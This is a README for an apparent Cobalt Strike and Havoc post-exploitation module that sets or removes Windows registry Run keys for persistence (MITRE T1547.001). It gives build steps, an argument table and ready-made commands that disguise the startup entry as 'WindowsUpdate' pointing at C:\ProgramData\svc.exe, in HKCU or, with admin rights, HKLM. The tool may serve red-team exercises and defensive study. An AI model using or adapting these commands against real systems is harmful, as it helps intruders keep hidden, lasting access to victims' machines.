# persistence-runkey

Creates or removes a Run key entry in the Windows registry for persistence.

MITRE ATT&CK: T1547.001 — Registry Run Keys / Startup Folder

## Build

Requires `x86_64-w64-mingw32-gcc`.

```bash
make
```

Produces `runkey.o`.

## Usage

```text
inline-execute /path/to/runkey.o <action> <hive> <value_name> [exe_path]
```

| Argument | Type | Required | Description |
|---|---|---|---|
| `action` | int | yes | `0` = create, `1` = remove |
| `hive` | int | yes | `0` = HKCU, `1` = HKLM |
| `value_name` | wide string | yes | Registry value name |
| `exe_path` | wide string | create only | Full path to executable |

### Cobalt Strike

```text
# Create HKCU Run key
inline-execute /path/to/runkey.o 0 0 WindowsUpdate C:\ProgramData\svc.exe

# Remove HKCU Run key
inline-execute /path/to/runkey.o 1 0 WindowsUpdate

# Create HKLM Run key (requires admin)
inline-execute /path/to/runkey.o 0 1 WindowsUpdate C:\ProgramData\svc.exe

# Remove HKLM Run key (requires admin)
inline-execute /path/to/runkey.o 1 1 WindowsUpdate
```

### Havoc

```text
# Create HKCU Run key
inline-execute /path/to/runkey.o 0 0 WindowsUpdate C:\ProgramData\svc.exe

# Remove HKCU Run key
inline-execute /path/to/runkey.o 1 0 WindowsUpdate
```

## Notes

- HKCU does not require admin; HKLM does.
- The registry path used is `Software\Microsoft\Windows\CurrentVersion\Run`.
- Both create and remove actions are supported in a single BOF.
- Reports the full registry path on success.
